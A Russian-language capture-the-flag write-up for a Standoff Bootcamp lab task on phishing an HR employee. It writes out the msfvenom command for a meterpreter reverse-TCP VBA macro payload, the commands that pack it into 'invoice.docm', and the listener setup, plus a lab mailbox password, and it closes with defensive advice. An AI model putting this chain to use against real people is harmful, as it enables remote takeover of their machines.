# [infra-6] Получите доступ к компьютеру сотрудника HR-департамента

| | |
|---|---|
| **Платформа / Событие** | Standoff Bootcamp 7 |
| **Категория** | infra |
| **Сложность** | easy |
| **Статус** | done |
| **Дата решения** | 2026-11-21 |
| **Ссылка на таск** | [task](https://hackbase.standoff365.com/battle/7/risk/445) |

## TL;DR

Фишинг с вложением: VBA-payload (`msfvenom -f vba`, meterpreter `reverse_tcp`) упакован в `invoice.docm` (`reddoc`) и отправлен на почту HR-сотрудника `t_mathis@edu.stf`; открытие документа даёт meterpreter-сессию с `TMATHIS` (`10.154.16.197`), флаг в `C:\hr.txt`: `d108ad16-2437-43ea-9b48-f3880acf9a64`.

## Description

Получите доступ к компьютеру HR-сотрудника `T. Mathis` и к содержимому файла `hr.txt`.

Подсказки:
> 1. Изучите, как работают фишиговые рассылки.
> a. Почитайте о фишинге и вариантах атак.
> b. Подумайте, как и какие атаки можно использовать.

> 2. Изучите возможность получения reverse shell.
> a. Узнайте, что такое reverse shell и как он реализуется.
> b. Подумайте, как вредоносный файл можно доставить на машину HR.

> 3. Изучите фишинговую рассылку с файлами и макросами.
> a. Создайте документ (docx, xlsx) с вредоносными макросами.
> b. Отправьте фишинговое письмо на полученные ранее почты HR.

# Solution

Что мы имеем?

- доступ к внутренней сети
- мы знаем про почту цели `t_mathis@edu.stf`
- и у нас есть доступ к компу `SDOTSON` 
- есть доступ к почте `s_dotson@edu.stf`:`ricardo`

# Solution

Сначала создадим вредоносный payload, который будет внедрен в word-файл

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.154.17.2 LPORT=4444 -f vba
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 355 bytes
Final size of vba file: 2758 bytes

# Далее msfvenom печатает готовый VBA-модуль (~2.7 КБ): Declare PtrSafe
# для CreateThread / VirtualAlloc / RtlMoveMemory, массив из 355 байт
# shellcode и обработчики Auto_Open / AutoOpen / Workbook_Open.
#
# ПОЛНЫЙ ЛИСТИНГ УДАЛЁН ИЗ WRITEUP'А: это работающий дроппер, Defender
# детектит такой текст как Trojan:VBS/Obfuse, а репозиторий с живым
# пейлоадом GitHub может пометить как malware и отключить.
# Для решения достаточно команды выше: её вывод сохраняем в payload.vba.
```

Поместим payload в файл `payload.vba`

```text
# payload.vba = вывод msfvenom -f vba из предыдущего шага, без изменений.
# Полный листинг удалён из writeup'а: это живой meterpreter-дроппер
# (VirtualAlloc -> RtlMoveMemory -> CreateThread + автозапуск Auto_Open).
# Публиковать его в репозитории нельзя: AV-детекты и блокировка GitHub.
```

Теперь создаем вредоносный файл:
```bash
reddoc docm -m payload.vba -o invoice
[+] invoice.docm
```

Теперь в отдельном терминале запустим слушателя:
```bash
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.154.17.2
set LPORT 4444
exploit
```

Теперь отправим вредоносный файл на почту цели.

Почему-то отправка через `s_dotson` не дала результата, поэтому
я отправлял от `r_andrews` и то несколько раз, чтобы увидеть заветные:
```bash
[*] Started reverse TCP handler on 10.154.17.2:4444

[*] Sending stage (203451 bytes) to 10.154.16.197
[*] Meterpreter session 1 opened (10.154.17.2:4444 -> 10.154.16.197:53521) at 2026-10-25 18:50:05 +0000

(Meterpreter 1)(C:\WINDOWS\system32) >
```

![fig1.png](fig1.png)

Флаг я снова нашел по адресу `C\hr.txt`: `d108ad16-2437-43ea-9b48-f3880acf9a64`

## Recon

К моменту задачи есть доступ во внутреннюю сеть, известен адрес цели `t_mathis@edu.stf`, доступ к почте `s_dotson@edu.stf` (пароль `ricardo`) и сессия на хосте `SDOTSON`. Подсказки задачи направляют к фишинговой рассылке с документом, содержащим вредоносные макросы.

## Steps

1. Сгенерировать VBA-payload: `msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.154.17.2 LPORT=4444 -f vba` → сохранить в `payload.vba` (обфусцированные вызовы `VirtualAlloc`/`RtlMoveMemory`/`CreateThread`, обработчики `Auto_Open`/`AutoOpen`/`Workbook_Open`).
2. Собрать документ: `reddoc docm -m payload.vba -o invoice` → `invoice.docm`.
3. Запустить слушателя: `msfconsole` → `use exploit/multi/handler`, `set payload windows/meterpreter/reverse_tcp`, `set LHOST 10.154.17.2`, `set LPORT 4444`, `exploit`.
4. Отправить `invoice.docm` на почту цели: отправка от `s_dotson` результата не дала, письма отправлены от `r_andrews` несколько раз.
5. Дождаться открытия документа: `Meterpreter session 1 opened (10.154.17.2:4444 -> 10.154.16.197:53521)` — сессия с хоста `TMATHIS`.
6. Прочитать флаг: `C:\hr.txt` → `d108ad16-2437-43ea-9b48-f3880acf9a64`.

## Artifacts

- `fig1.png` — скриншот полученной meterpreter-сессии.

## Why it works

Класс атаки — фишинг с вредоносным вложением и исполнение пользователем: документ с VBA-макросом при открытии выделяет память через `VirtualAlloc`, копирует туда shellcode и запускает его в новом потоке (`CreateThread`), после чего meterpreter соединяется обратно с атакующим (reverse TCP). Сработало сочетание факторов: макросы в Word разрешены, а письмо отправлено с валидного внутреннего адреса `r_andrews@edu.stf`, что снижает настороженность получателя. Отдельно помогает то, что вектору не нужен входящий доступ к жертве — соединение инициирует сама машина жертвы.

## Defense

- Блокировать макросы в документах из интернета (Mark of the Web): групповая политика на запрет макросов без исключений для типовых пользователей.
- На почтовом шлюзе: анализ вложений в песочнице, детект активного содержимого Office, маркировка внешних писем.
- Egress-фильтрация рабочих станций (запрет исходящих соединений на произвольные хосты/порты) — ломает reverse shell и C2.

## References

- Anti-phishing protection (Microsoft Learn): https://learn.microsoft.com/en-us/microsoft-365/security/office-365-security/anti-phishing-protection-about
